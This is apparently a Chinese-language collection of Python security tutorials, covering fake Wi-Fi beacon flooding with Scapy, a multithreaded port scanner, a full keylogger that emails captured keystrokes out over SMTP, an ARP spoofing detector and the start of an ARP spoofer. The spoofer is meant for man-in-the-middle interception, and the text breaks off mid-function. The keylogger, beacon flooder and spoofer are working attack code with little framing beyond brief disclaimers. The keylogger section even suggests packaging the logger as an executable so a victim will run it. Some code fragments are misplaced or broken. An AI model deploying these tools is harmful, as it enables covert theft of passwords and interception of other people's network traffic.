你是否曾想过你的笔记本电脑或手机是如何知道附近有哪些可用无线网络的？这其实很简单。无线接入点会持续向所有附近的无线设备发送[信标帧](https://en.wikipedia.org/wiki/Beacon_frame)；这些帧包含有关接入点的信息，例如 SSID（名称）、加密类型、MAC 地址等。

在本教程中，你将学习如何使用 Python 中的 [Scapy](https://scapy.net/) 库向空中发送信标帧，以成功伪造接入点！

本教程需要安装的必要软件包：

```
pip3 install faker scapy
```

为确保 Scapy 正确安装，请参阅此[教程](https://scapy.readthedocs.io/en/latest/installation.html)或查看[官方 scapy 文档](https://scapy.readthedocs.io/en/latest/installation.html)以获取所有环境的完整安装说明。

强烈建议你使用 [Kali Linux](https://www.kali.org/) 环境，因为它提供了本教程中我们需要的预装工具。

在我们深入研究令人兴奋的代码之前，你需要在网络接口卡上启用[监听模式](https://www.aircrack-ng.org/doku.php?id=monitor_mode)：

- 你需要确保你使用的是基于 Unix 的系统。
- 安装 [aircrack-ng](https://www.aircrack-ng.org/) 工具：

  ```
  apt-get install aircrack-ng
  ```

> **注意：** aircrack-ng 工具在 Kali Linux 中是预装的，所以如果你使用的是 Kali，就不应该运行此命令。

- 使用 airmon-ng 命令启用监听模式：

  ```
  root@rockikz:~# airmon-ng check kill

  Killing these processes:
    PID Name
    735 wpa_supplicant

  root@rockikz:~# airmon-ng start wlan0

  PHY Interface Driver Chipset
  phy0 wlan0 ath9k_htc Atheros Communications, Inc. TP-Link TL-WN821N v3 / TL-WN822N v2 802.11n [Atheros AR7010+AR9287]

  (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
  (mac80211 station mode vif disabled for [phy0]wlan0)
  ```

> **注意：** 在我的情况下，我的 USB WLAN 棒被命名为 wlan0，你应该运行 ifconfig 命令来查看你的正确网络接口名称。

好了，现在一切都准备就绪，让我们先从一个简单的示例开始：

```
from scapy.all import *

# 用于发送信标帧的接口，必须处于监听模式
iface = "wlan0mon"
# 生成一个随机 MAC 地址（scapy 内置）
sender_mac = RandMAC()
# SSID（接入点名称）
ssid = "Test"
# 802.11 帧
dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
              addr2=sender_mac, addr3=sender_mac)
# 信标层
beacon = Dot11Beacon()
# 将 ssid 放入帧中
essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
# 堆叠所有层并添加一个 RadioTap
frame = RadioTap()/dot11/beacon/essid
# 每 100 毫秒在第 2 层无限发送帧
# 使用 `iface` 接口
sendp(frame, inter=0.1, iface=iface, loop=1)
```

上面的代码执行以下操作：

我们生成一个随机 MAC 地址并设置我们想要创建的接入点的名称，然后我们创建一个 [802.11 帧](https://www.google.com/search?q=802.11+frame)。字段如下：

- **type=0**：表示它是一个管理帧。
- **subtype=8**：表示此管理帧是信标帧。
- **addr1**：指目标 MAC 地址，换句话说，就是接收方的MAC地址。这里我们使用广播地址（"ff:ff:ff:ff:ff:ff"）。如果你希望这个伪造的接入点仅出现在目标设备上，可以使用目标设备的MAC地址。

- **addr2：** 源MAC地址，即发送方的MAC地址。
- **addr3：** 接入点的MAC地址。

**相关：** *如何在Python中制作MAC地址修改器*

因此，我们应该使用相同的MAC地址作为addr2和addr3，因为发送方就是接入点！

我们创建包含SSID信息的信标帧，然后将它们全部堆叠起来，并使用Scapy的`sendp()`函数发送。

在将接口设置为监听模式并执行脚本后，我们应该能在可用Wi-Fi接入点列表中看到类似这样的内容：

![](img/ce56e3401d1cf59e9d69052094d3d98b_202_0.png)

现在让我们做得更花哨一点，同时创建多个伪造接入点：

```python
from scapy.all import *
from threading import Thread
from faker import Faker

def send_beacon(ssid, mac, infinite=True):
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=mac, addr3=mac)
    # ESS+privacy to appear as secured on some devices
    beacon = Dot11Beacon(cap="ESS+privacy")
    essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
    frame = RadioTap()/dot11/beacon/essid
    sendp(frame, inter=0.1, loop=1, iface=iface, verbose=0)

if __name__ == "__main__":
    # number of access points
    n_ap = 5
    iface = "wlan0mon"
    # generate random SSIDs and MACs
    faker = Faker()
    ssids_macs = [ (faker.name(), faker.mac_address()) for i in range(n_ap) ]
    for ssid, mac in ssids_macs:
        Thread(target=send_beacon, args=(ssid, mac)).start()
```

我在这里所做的只是将之前的代码行包装在一个函数中，使用faker包生成随机的MAC地址和SSID，然后为每个接入点启动一个独立的线程。一旦你执行脚本，接口将每100毫秒（至少在理论上）发送五个信标。这将导致出现五个伪造的接入点。看看这个：

![](img/ce56e3401d1cf59e9d69052094d3d98b_204_0.png)

这是在Android操作系统上的样子：

![](img/ce56e3401d1cf59e9d69052094d3d98b_205_0.png)

如果你不确定如何使用线程，请查看[这个教程](this tutorial)。

这太神奇了。请注意，尝试连接到这些接入点中的任何一个都会失败，因为它们不是真正的接入点，只是一个幻象！

## 如何在Python中制作端口扫描器

学习如何使用套接字在Python中编写端口扫描器，从一个简单的端口扫描器开始，然后深入到一个可靠的、可用于实际的多线程端口扫描器版本。

端口扫描是一种确定网络设备（无论是服务器、路由器还是普通计算机）上哪些端口开放的扫描方法。端口扫描器只是一个设计用于探测主机开放端口的脚本或程序。

在本教程中，你将能够使用[socket](https://realpython.com/python-sockets/)库制作自己的Python端口扫描器。这个简单端口扫描器背后的基本思想是尝试通过一系列端口连接到特定主机（网站、服务器或任何连接到互联网/网络的设备），如果成功建立连接，则意味着该端口是开放的。

例如，当你加载这个网页时，你已经在端口80上与这个网站建立了连接，同样，这个脚本将尝试连接到主机，但在多个端口上。这类工具对黑客和渗透测试人员很有用，所以不要在你没有权限测试的主机上使用这个工具！

目录：

- [简单端口扫描器](#)
- [快速（多线程）端口扫描器](#)
- [结论](#)

**另请阅读：** [如何在Python中暴力破解ZIP文件密码](#)。

可选地，你需要安装`colorama`模块以[彩色打印](#)：

```
pip3 install colorama
```

### 简单端口扫描器

首先，让我们从制作一个简单的端口扫描器开始，导入`socket`模块：

```python
import socket # for connecting
from colorama import init, Fore

# some colors
init()
GREEN = Fore.GREEN
RESET = Fore.RESET
GRAY = Fore.LIGHTBLACK_EX
```

注意：`socket`模块已经安装在你的机器上，它是[Python标准库](https://docs.python.org/3/library/)中的一个内置模块，所以你不需要安装任何东西。

socket模块为我们提供了套接字操作、用于网络相关任务的函数等。它们在互联网上被广泛使用，因为它们是任何网络连接的基础。任何网络通信都通过套接字进行，更多细节请参阅[Python官方文档](https://docs.python.org/3/library/socket.html)。

我们将在这里使用`colorama`，只是为了在端口开放时以绿色打印，在关闭时以灰色打印。

让我们定义负责确定端口是否开放的函数：

```python
def is_port_open(host, port):
    """
    determine whether `host` has the `port` open
    """
    # creates a new socket
    s = socket.socket()
    try:
        # tries to connect to host using that port
        s.connect((host, port))
        # make timeout if you want it a little faster ( less accuracy )
        # s.settimeout(0.2)
    except:
        # cannot connect, port is closed
        # return false
        return False
    else:
        # the connection was established, port is open!
        return True
```

`s.connect((host, port))`函数尝试使用`(host, port)`元组将套接字连接到远程地址，当它无法连接到该主机时会引发异常，这就是为什么我们将那行代码包装在try-except块中，这样每当引发异常时，就表明端口实际上是关闭的，否则就是开放的。

现在让我们使用上面的函数并遍历一系列端口：

```python
# get the host from the user
host = input("Enter the host:")
# iterate over ports, from 1 to 1024
for port in range(1, 1025):
    if is_port_open(host, port):
        print(f"{GREEN}[+] {host}:{port} is open    {RESET}")
    else:
        print(f"{GRAY}[!] {host}:{port} is closed  {RESET}", end="\r")
```

上面的代码将扫描从1到1024的端口，如果你想的话，可以将范围更改为65535，但这将需要更长的时间才能完成。

当你尝试运行它时，你会立即注意到脚本相当慢，好吧，如果我们设置大约200毫秒的超时（使用`settimeout(0.2)`方法），我们可以解决这个问题。然而，这实际上会降低侦察的准确性，特别是当你的延迟相当高时。因此，我们需要一种更好的方法来加速这个过程。

**另请阅读：** [如何在Python中使用Shodan API](https://www.thepythoncode.com/article/use-shodan-api-in-python)。

### 快速（多线程）端口扫描器

现在让我们将简单的端口扫描器提升到一个更高的水平。在本节中，我们将编写一个多线程端口扫描器，能够同时扫描200个或更多端口。

下面的代码实际上是我们之前看到的同一个函数，负责扫描单个端口。由于我们[使用线程](https://example.com)，我们需要使用锁，以便一次只有一个线程可以打印，否则输出会混乱，我们将无法读取任何有用的信息：

```python
import argparse
import socket # for connecting
from colorama import init, Fore
from threading import Thread, Lock
from queue import Queue

# some colors
init()
GREEN = Fore.GREEN
RESET = Fore.RESET
GRAY = Fore.LIGHTBLACK_EX

# number of threads, feel free to tune this parameter as you wish
N_THREADS = 200
# thread queue
q = Queue()
print_lock = Lock()

def port_scan(port):
    """
    Scan a port on the global variable `host`
    """
    try:
        s = socket.socket()
        s.connect((host, port))
    except:
        with print_lock:
            print(f"{GRAY}{host}:{port} - closed{RESET}")
    else:
        with print_lock:
            print(f"{GREEN}{host}:{port} - open{RESET}")
    finally:
        s.close()

def scan_thread():
    while True:
        # get an port from the queue
        worker = q.get()
        # scan that port number on host
        port_scan(worker)
        # tells the queue that the scanning for that port is done
        q.task_done()

def main(host, ports):
    global host
    host = host
    for t in range(N_THREADS):
        # for each thread, start it
        t = Thread(target=scan_thread)
        # set as daemon (dies when main thread dies)
        t.daemon = True
        # start the daemon thread
        t.start()
    for worker in ports:
        # for each port, put it in the queue (to let the thread handle it)
        q.put(worker)
    # wait the queue (threads) to finish
    q.join()

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Threaded port scanner")
    parser.add_argument("host", help="Host to scan.")
    parser.add_argument(
        "--ports",
        dest="port_range",
        default="1-1024",
        help="Range of ports to scan, default is 1-1024",
    )
    args = parser.parse_args()
    host, port_range = args.host, args.port_range

    start_port, end_port = port_range.split("-")
    start_port, end_port = int(start_port), int(end_port)

    ports = [p for p in range(start_port, end_port + 1)]

    main(host, ports)
```

## 项目 24：用 Python 构建端口扫描器

```python
s = socket.socket()
s.connect((host, port))
except:
    with print_lock:
        print(f"{GRAY}{host:15}:{port:5} is closed  {RESET}", end='\r')
else:
    with print_lock:
        print(f"{GREEN}{host:15}:{port:5} is open    {RESET}")
finally:
    s.close()
```

所以这次函数不返回任何东西，我们只想打印端口是否开放（当然，你可以随意修改）。

我们使用了内置的 [queue 模块](https://docs.python.org/3/library/queue.html) 中的 `Queue()` 类，它将帮助我们处理端口。下面的两个函数用于生成端口编号并填充队列，以及[使用线程](https://docs.python.org/3/library/threading.html)来消费它们：

```python
def scan_thread():
    global q
    while True:
        # get the port number from the queue
        worker = q.get()
        # scan that port number
        port_scan(worker)
        # tells the queue that the scanning for that port
        # is done
        q.task_done()
```

```python
def main(host, ports):
    global q
    for t in range(N_THREADS):
        # for each thread, start it
        t = Thread(target=scan_thread)
        # when we set daemon to true, that thread will end when the main thread ends
        t.daemon = True
        # start the daemon thread
        t.start()
    for worker in ports:
        # for each port, put that port into the queue
        # to start scanning
        q.put(worker)
    # wait the threads ( port scanners ) to finish
    q.join()
```

`scan_thread()` 函数的工作是从队列中获取端口号并进行扫描，然后将其添加到已完成的任务中，而 `main()` 函数负责用端口号填充队列，并生成 `N_THREADS` 个线程来消费它们。

注意 `q.get()` 会阻塞，直到队列中有一个可用的项目。`q.put()` 将一个项目放入队列，`q.join()` 等待所有[守护线程](https://en.wikipedia.org/wiki/Daemon_(computing))完成（清空队列）。

最后，让我们创建一个简单的参数解析器，这样我们就可以从命令行传递主机和端口号范围：

```python
if __name__ == "__main__":
    # parse some parameters passed
    parser = argparse.ArgumentParser(description="Simple port scanner")
    parser.add_argument("host", help="Host to scan.")
    parser.add_argument("--ports", "-p", dest="port_range", default="1-65535", help="Port range to scan, default is 1-65535 (all ports)")
    args = parser.parse_args()
    host, port_range = args.host, args.port_range

    start_port, end_port = port_range.split("-")
    start_port, end_port = int(start_port), int(end_port)

    ports = [ p for p in range(start_port, end_port)]

    main(host, ports)
```

这是我尝试扫描我的家庭路由器时的截图：

![](img/ce56e3401d1cf59e9d69052094d3d98b_213_0.png)

## 结论

太棒了！它在不到 2 秒的时间内完成了 5000 个端口的扫描！你可以使用默认范围（1 到 65535），这将需要几秒钟才能完成。

如果你看到你的扫描器卡在单个端口上，这表明你需要减少线程数。如果你探测的服务器延迟较高，你应该将 `N_THREADS` 减少到 100、50 甚至更低，尝试调整这个参数。

端口扫描在许多情况下被证明是有用的。授权的渗透测试人员可以使用此工具查看哪些端口是开放的，并揭示潜在安全设备（如防火墙）的存在，以及测试网络安全性和设备强度。

它也是黑客常用的侦察工具，用于寻找弱点以获取目标机器的访问权限。

大多数渗透测试人员经常使用 [Nmap 扫描端口](https://nmap.org/)，因为它不仅提供端口扫描，还显示正在运行的服务和操作系统，以及更高级的技术。

> **免责声明：** *请注意，此脚本旨在供个人测试自己的设备和学习 Python，如果被滥用，我将不承担任何责任。*

## 项目 25：用 Python 制作键盘记录器

从零开始创建和实现一个键盘记录器，使用 Python 和 keyboard 库记录键盘按键并将其发送到电子邮件或保存为日志文件。

[键盘记录器](https://en.wikipedia.org/wiki/Keystroke_logging)是一种监控技术，用于监控和记录在特定计算机键盘上输入的每个按键。在本教程中，你将学习如何用 Python 编写键盘记录器。

你可能想知道键盘记录器为什么有用？嗯，当黑客（或脚本小子）将其用于不道德的目的时，他/她会记录你在键盘上输入的所有内容，包括你的凭据（信用卡号、密码等）。

本教程的目的是让你了解这类脚本，并学习如何自己实现此类恶意脚本以用于教育目的。让我们开始吧！

首先，我们需要安装一个名为 [keyboard](https://pypi.org/project/keyboard/) 的模块，转到终端或命令提示符并输入：

```
$ pip install keyboard
```

此模块允许你完全控制键盘、挂钩全局事件、注册热键、模拟按键等等，而且它是一个小模块。

那么，Python 脚本将执行以下操作：

- 在后台监听按键。
- 每当按下并释放一个键时，我们将其添加到一个全局字符串变量中。
- 每 N 分钟，将此字符串变量的内容报告到本地文件（[上传到 FTP 服务器](https://www.pythonforbeginners.com/ftp/ftp-in-python)或[使用 Google Drive API](https://developers.google.com/drive/api/v3/quickstart/python)）或通过电子邮件发送。

让我们从导入必要的模块开始：

```python
import keyboard # for keylogs
import smtplib # for sending email using SMTP protocol (gmail)
# Timer is to make a method runs after an `interval` amount of time
from threading import Timer
from datetime import datetime
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
```

如果你选择通过电子邮件报告按键日志，那么你应该在 Outlook 或任何其他提供商设置一个电子邮件帐户，并确保允许第三方应用程序通过电子邮件和密码登录。

**注意：** *从 2022 年 5 月 30 日起，Google 不再支持使用第三方应用或设备，这些应用或设备要求你仅使用用户名和密码登录你的 Google 帐户。因此，此代码将不适用于 Gmail 帐户。如果你想在 Python 中与你的 Gmail 帐户交互，我强烈建议你改用 [Gmail API 教程](https://realpython.com/python-gmail-api/)。*

现在让我们初始化参数：

```python
SEND_REPORT_EVERY = 60 # in seconds, 60 means 1 minute and so on
EMAIL_ADDRESS = "email@provider.tld"
EMAIL_PASSWORD = "password_here"
```

**注意：** *显然，你需要输入正确的电子邮件凭据；否则，通过电子邮件报告将无法工作。*

将 `SEND_REPORT_EVERY` 设置为 60 意味着我们每 60 秒（即一分钟）报告一次按键日志。请根据需要随意编辑。

表示键盘记录器的最佳方式是为其创建一个类，此类中的每个方法执行特定任务：

```python
class Keylogger:
    def __init__(self, interval, report_method="email"):
        # we gonna pass SEND_REPORT_EVERY to interval
        self.interval = interval
        self.report_method = report_method
        # this is the string variable that contains the log of all
        # the keystrokes within `self.interval`
        self.log = ""
        # record start & end datetimes
        self.start_dt = datetime.now()
        self.end_dt = datetime.now()
```

我们将 `report_method` 默认设置为 "email"，这表示我们将按键日志发送到我们的电子邮件，你稍后会看到我们如何传递 "file"，它将保存到本地文件。

现在，我们需要使用 `keyboard` 的 `on_release()` 函数，该函数接受一个回调，该回调将在每个 `KEY_UP` 事件（当你释放键盘上的一个键时）被调用，此回调接受一个参数，即一个具有 `name` 属性的 `KeyboardEvent`，让我们实现它：

```python
def callback(self, event):
    """
    This callback is invoked whenever a keyboard event is occured
    (i.e when a key is released in this example)
    """
    name = event.name
    if len(name) > 1:
        # not a character, special key (e.g ctrl, alt, etc.)
        # uppercase with []
        if name == "space":
            # " " instead of "space"
            name = " "
        elif name == "enter":
            # add a new line whenever an ENTER is pressed
            name = "[ENTER]\n"
        elif name == "decimal":
            name = "."
        else:
            # replace spaces with underscores
            name = name.replace(" ", "_")
            name = f"[{name.upper()}]"
```

## 最后，将按键名称添加到我们的全局 `self.log` 变量中
self.log += name
```

因此，每当释放一个按键时，按下的按键就会被追加到 `self.log` 字符串变量中。

如果我们选择将按键日志报告到本地文件，以下方法负责处理：

```python
def update_filename(self):
    # 构造由开始和结束日期时间标识的文件名
    start_dt_str = str(self.start_dt)[:-7].replace(" ", "-").replace(":", "")
    end_dt_str = str(self.end_dt)[:-7].replace(" ", "-").replace(":", "")
    self.filename = f"keylog-{start_dt_str}_{end_dt_str}"
```

```python
def report_to_file(self):
    """此方法在当前目录创建一个日志文件，其中包含
    `self.log` 变量中的当前按键日志"""
    # 以写模式打开文件（创建它）
    with open(f"{self.filename}.txt", "w") as f:
        # 将按键日志写入文件
        print(self.log, file=f)
    print(f"[+] 已保存 {self.filename}.txt")
```

`update_filename()` 方法很简单；我们获取记录的日期时间并将其转换为可读的字符串。之后，我们基于这些日期构造一个文件名，我们将用它来命名我们的日志文件。

`report_to_file()` 方法创建一个以 `self.filename` 命名的新文件，并将按键日志保存在那里。

然后我们需要实现一个方法，给定一条消息（在这种情况下是按键日志），将其作为电子邮件发送（有关如何操作的更多信息，请参阅本教程）：

```python
def prepare_mail(self, message):
    """从文本构造 MIMEMultipart 的实用函数
    它同时创建 HTML 版本和文本版本
    以作为电子邮件发送"""
    msg = MIMEMultipart("alternative")
    msg["From"] = EMAIL_ADDRESS
    msg["To"] = EMAIL_ADDRESS
    msg["Subject"] = "键盘记录器日志"
    # 简单段落，可随意编辑
    html = f"<p>{message}</p>"
    text_part = MIMEText(message, "plain")
    html_part = MIMEText(html, "html")
    msg.attach(text_part)
    msg.attach(html_part)
    # 构造邮件后，将其转换回字符串消息
    return msg.as_string()

def sendmail(self, email, password, message, verbose=1):
    # 管理与 SMTP 服务器的连接
    # 在我们的例子中，是用于 Microsoft365、Outlook、Hotmail 和 live.com
    server = smtplib.SMTP(host="smtp.office365.com", port=587)
    # 以 TLS 模式连接到 SMTP 服务器（为了安全）
    server.starttls()
    # 登录到电子邮件账户
    server.login(email, password)
    # 准备好后发送实际消息
    server.sendmail(email, email, self.prepare_mail(message))
    # 终止会话
    server.quit()
    if verbose:
        print(f"{datetime.now()} - 已向 {email} 发送包含以下内容的电子邮件：{message}")
```

`prepare_mail()` 方法接收一条普通 Python 字符串消息，并构造一个 `MIMEMultipart` 对象，该对象帮助我们同时制作邮件的 HTML 版本和文本版本。

然后我们在 `sendmail()` 中使用 `prepare_mail()` 方法来发送电子邮件。请注意，我们使用了 Office365 SMTP 服务器来登录我们的电子邮件账户，如果你使用其他提供商，请确保使用他们的 SMTP 服务器，查看[此常见电子邮件提供商的 SMTP 服务器列表](https://www.emailjs.com/blog/smtp-servers/)。

最后，我们终止 SMTP 连接并打印一条简单消息。

接下来，我们制作一个每隔一段时间报告按键日志的方法。换句话说，每次调用 `sendmail()` 或 `report_to_file()`：

```python
def report(self):
    """
    此函数每隔 `self.interval` 被调用一次
    它基本上发送按键日志并重置 `self.log` 变量
    """
    if self.log:
        # 如果日志中有内容，则报告它
        self.end_dt = datetime.now()
        # 更新 `self.filename`
        self.update_filename()
        if self.report_method == "email":
            self.sendmail(EMAIL_ADDRESS, EMAIL_PASSWORD, self.log)
        elif self.report_method == "file":
            self.report_to_file()
        # 如果你不想在控制台打印，请注释掉下面这行
        print(f"[{self.filename}] - {self.log}")
        self.start_dt = datetime.now()
        self.log = ""
        timer = Timer(interval=self.interval, function=self.report)
        # 将线程设置为守护线程（当主线程死亡时它也会死亡）
        timer.daemon = True
        # 启动计时器
        timer.start()
```

因此，我们检查 `self.log` 变量是否有内容（用户在该时间段内按下了某些键），如果有，则通过将其保存到本地文件或作为电子邮件发送来报告它。

然后我们将 `self.interval`（在本教程中，我将其设置为 1 分钟或 60 秒，你可以根据需要调整）和函数 `self.report()` 传递给 `Timer()` 类，然后在将其设置为[守护线程](https://realpython.com/intro-to-python-threading/#daemon-threads)后调用 start() 方法。

这样，我们刚刚实现的方法会将按键发送到电子邮件或保存到本地文件（基于 `report_method`），并在单独的线程中每隔 `self.interval` 秒递归调用自身。

让我们定义调用 `on_release()` 方法的方法：

```python
def start(self):
    # 记录开始日期时间
    self.start_dt = datetime.now()
    # 启动键盘记录器
    keyboard.on_release(callback=self.callback)
    # 开始报告按键日志
    self.report()
    # 生成一条简单消息
    print(f"{datetime.now()} - 已启动键盘记录器")
    # 阻塞当前线程，等待按下 CTRL+C
    keyboard.wait()
```

有关如何使用 `keyboard` 模块的更多信息，请查看[本教程](https://github.com/boppreh/keyboard#usage)。

这个 `start()` 方法是我们将在类外部使用的方法，因为它是核心方法，我们使用 `keyboard.on_release()` 方法来传递我们之前定义的 `callback()` 方法。

之后，我们调用在单独线程上运行的 `self.report()` 方法，最后我们使用 `keyboard` 模块的 `wait()` 方法来阻塞当前线程，这样我们就可以使用 CTRL+C 退出程序。

我们基本上完成了 `Keylogger` 类，现在我们需要做的就是实例化我们刚刚创建的这个类：

```python
if __name__ == "__main__":
    # 如果你想要一个将日志发送到你邮箱的键盘记录器
    # keylogger = Keylogger(interval=SEND_REPORT_EVERY, report_method="email")
    # 如果你想要一个将按键日志记录到本地文件的键盘记录器
    # （然后使用你喜欢的方法发送它）
    keylogger = Keylogger(interval=SEND_REPORT_EVERY, report_method="file")
    keylogger.start()
```

如果你想通过电子邮件接收报告，那么你应该取消注释第一个实例化，其中 `report_method="email"`。否则，如果你想通过文件将按键日志报告到当前目录，那么你应该使用第二个，`report_method` 设置为 `"file"`。

当你使用电子邮件报告执行脚本时，它会记录你的按键，每分钟后，它会将所有日志发送到电子邮件，试试看！

以下是一分钟后我在电子邮件中收到的内容：

```
[ENTER]
[ENTER]
[ENTER]
[ENTER]
ok ok [ENTER]
installs a global listener on all available keyboards, invoking callback each time a key is pressed or released[RIGHT_SHIFT].[ENTER]
[ENTER]
[ENTER]
.[ENTER]
```

这实际上就是我在那段时间内在个人键盘上按下的内容！

当你使用 `report_method="file"`（默认）运行它时，你应该开始在当前目录中看到每分钟生成的日志文件：

![](img/ce56e3401d1cf59e9d69052094d3d98b_223_0.png)

你会在控制台中看到类似这样的输出：

```
[+] 已保存 keylog-2020-12-18-150850_2020-12-18-150950.txt
[+] 已保存 keylog-2020-12-18-150950_2020-12-18-151050.txt
[+] 已保存 keylog-2020-12-18-151050_2020-12-18-151150.txt
[+] 已保存 keylog-2020-12-18-151150_2020-12-18-151250.txt
...
```

## 结论

现在你可以扩展此功能以[通过网络发送日志文件](send the log files)，或者你可以[使用 Google Drive API](use Google Drive API) 将它们上传到你的云端硬盘，或者你甚至可以[将它们上传到你的 FTP 服务器](upload them to your FTP server)。

此外，由于没有人会执行 `.py` 文件，你可以使用 Pyinstaller 等开源库[将此代码构建为可执行文件](build this code into an executable)。

## 项目 26：使用 Python 中的 Scapy 检测 ARP 欺骗攻击

编写一个简单的 Python 脚本，使用 Scapy 来识别和检测网络中的 ARP 欺骗攻击。

在[上一个教程](previous tutorial)中，我们使用 Scapy 构建了一个 ARP 欺骗脚本，一旦正确建立，任何发往目标主机的流量都会被发送到攻击者的主机，现在你可能想知道，我们如何检测这类攻击？嗯，这就是我们将在本教程中要做的。

我们将构建的脚本背后的基本思想是持续嗅探网络中的数据包（被动监控或扫描），一旦收到 ARP 数据包，我们分析两个组件：

- 源 MAC 地址（可能被欺骗）。
- 发送者的真实 MAC 地址（我们可以通过发起（源IP地址的ARP请求）。

然后我们比较这两者。如果它们不相同，那么我们肯定正遭受ARP欺骗攻击！

## 编写脚本

首先，让我们导入所需的库（你需要先安装Scapy，请参考这个[教程](tutorial)或[Scapy官方文档](the official Scapy documentation)进行安装）：

```
from scapy.all import Ether, ARP, srp, sniff, conf
```

然后我们需要一个函数，给定一个IP地址，它会发送ARP请求并获取该IP地址的真实MAC地址：

```
def get_mac(ip):
    """
    Returns the MAC address of `ip`, if it is unable to find it
    for some reason, throws `IndexError`
    """
    p = Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip)
    result = srp(p, timeout=3, verbose=False)[0]
    return result[0][1].hwsrc
```

之后，我们将使用的`sniff()`函数需要一个回调（或函数）来应用于每个嗅探到的数据包，让我们定义它：

```
def process(packet):
    # if the packet is an ARP packet
    if packet.haslayer(ARP):
        # if it is an ARP response (ARP reply)
        if packet[ARP].op == 2:
            try:
                # get the real MAC address of the sender
                real_mac = get_mac(packet[ARP].psrc)
                # get the MAC address from the packet sent to us
                response_mac = packet[ARP].hwsrc
                # if they're different, definitely there is an attack
                if real_mac != response_mac:
                    print(f"[!] You are under attack, REAL-MAC: {real_mac.upper()}, FAKE-MAC: {response_mac.upper()}")
            except IndexError:
                # unable to find the real mac
                # may be a fake IP or firewall is blocking packets
                pass
```

注意：Scapy将ARP数据包的类型编码在一个名为“op”的字段中，代表操作。默认情况下，“op”为1或“who-has”，表示ARP请求；为2或“is-at”，表示ARP回复。

如你所见，上述函数检查ARP数据包。更准确地说，是ARP回复，然后比较真实MAC地址和响应MAC地址（即数据包本身发送的地址）。

我们现在需要做的就是调用`sniff()`函数，并传入上面编写的回调：

```
sniff(store=False, prn=process)
```

注意：`store=False`告诉`sniff()`函数丢弃嗅探到的数据包，而不是将它们存储在内存中，这在脚本运行很长时间时很有用。

当你尝试运行脚本时，显然什么都不会发生，但当攻击者试图像下图所示那样欺骗你的ARP缓存时：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.105 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
```

ARP欺骗检测器（显然在另一台机器上运行）将自动响应：

```
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
[!] You are under attack, REAL-MAC: 64:70:02:07:40:50, FAKE-MAC: E8:94:F6:C4:97:3F
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
[!] You are under attack, REAL-MAC: E8:94:F6:C4:97:3F, FAKE-MAC: 64:70:02:07:40:50
```

好了，就是这样！

为了防止这种中间人攻击，你需要使用[动态ARP检测](https://www.google.com/search?q=Dynamic+ARP+Inspection)，这是一种安全功能，可以自动拒绝我们刚刚检测到的恶意ARP数据包。

以下是一些延伸阅读：

- [检测和预防ARP投毒攻击。](https://www.google.com/search?q=Detecting+and+Preventing+ARP+Poison+attacks)
- [使用Scapy在Python中构建ARP欺骗器。](https://www.google.com/search?q=Building+an+ARP+Spoofer+in+Python+using+Scapy)
- [XArp – 高级ARP欺骗检测。](https://www.google.com/search?q=XArp+%E2%80%93+Advanced+ARP+Spoofing+Detection)

## 项目27：使用Scapy在Python中构建ARP欺骗器

使用Scapy在Python中构建和创建ARP欺骗脚本，以便能够作为中间人监控、拦截和修改网络中的数据包。

在本教程中，我们将使用Python中的[Scapy](Scapy)库构建一个[ARP欺骗](ARP spoof)脚本。

## 什么是ARP欺骗

简而言之，这是一种获得中间人处境的方法。从技术上讲，这是一种攻击者向网络（或特定主机）发送伪造的ARP数据包（虚假数据包）的技术，使攻击者能够实时拦截、更改或修改网络流量。

一旦你（作为攻击者）成为中间人，你实际上可以拦截或更改进出受害者设备的所有内容。因此，在本教程中，我们将编写一个Python脚本来实现这一点。

在常规网络中，所有设备都正常与网关通信，然后连接到互联网，如下图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_228_0.png)

现在攻击者需要向两个主机发送ARP响应：

- 向网关发送ARP响应，声称“我有受害者的IP地址”。
- 向受害者发送ARP响应，声称“我有网关的IP地址”。

![](img/ce56e3401d1cf59e9d69052094d3d98b_229_0.png)

一旦攻击者执行ARP欺骗攻击，如上图所示，他们将处于中间人处境：

![](img/ce56e3401d1cf59e9d69052094d3d98b_230_0.png)

此时，一旦受害者发送任何数据包（例如HTTP请求），它将首先经过攻击者的机器。然后攻击者会将数据包转发到网关，因此你可能注意到，受害者并不知道攻击。换句话说，他们无法发现自己正在被攻击。

好了，理论部分就到这里！在我们开始之前，你需要安装所需的库：

```
bash
pip3 install scapy
```

如果你使用的是Windows，请查看[本教程](https://example.com)以使Scapy在你的机器上正常工作。此外，你需要安装[pywin32](https://pypi.org/project/pywin32/)，如下所示：

```
bash
pip3 install pywin32
```

## 编写Python脚本

首先，我们需要导入必要的模块：

```
from scapy.all import Ether, ARP, srp, send
import argparse
import time
import os
import sys
```

注意：你需要在你的机器上安装Scapy库，请参考这篇[文章](post)或Scapy的官方网站[website](website)。

首先，我需要提到我们需要启用[IP转发](IP forwarding enabled)。

在各种平台上启用IP路由的方法有很多。但是，我在这里制作了一个Python模块[here](here)，可以在Windows上启用IP路由，无需担心任何事情。

对于类Unix用户（本教程建议的平台），你需要编辑文件“/proc/sys/net/ipv4/ip_forward”，这需要root权限，并将值设置为1表示启用，更多信息请查看[本教程](this tutorial)。无论如何，这个函数可以做到：

```
def _enable_linux_iproute():
    """
    Enables IP route ( IP Forward ) in linux-based distro
    """
    file_path = "/proc/sys/net/ipv4/ip_forward"
    with open(file_path) as f:
        if f.read() == 1:
            # already enabled
            return
    with open(file_path, "w") as f:
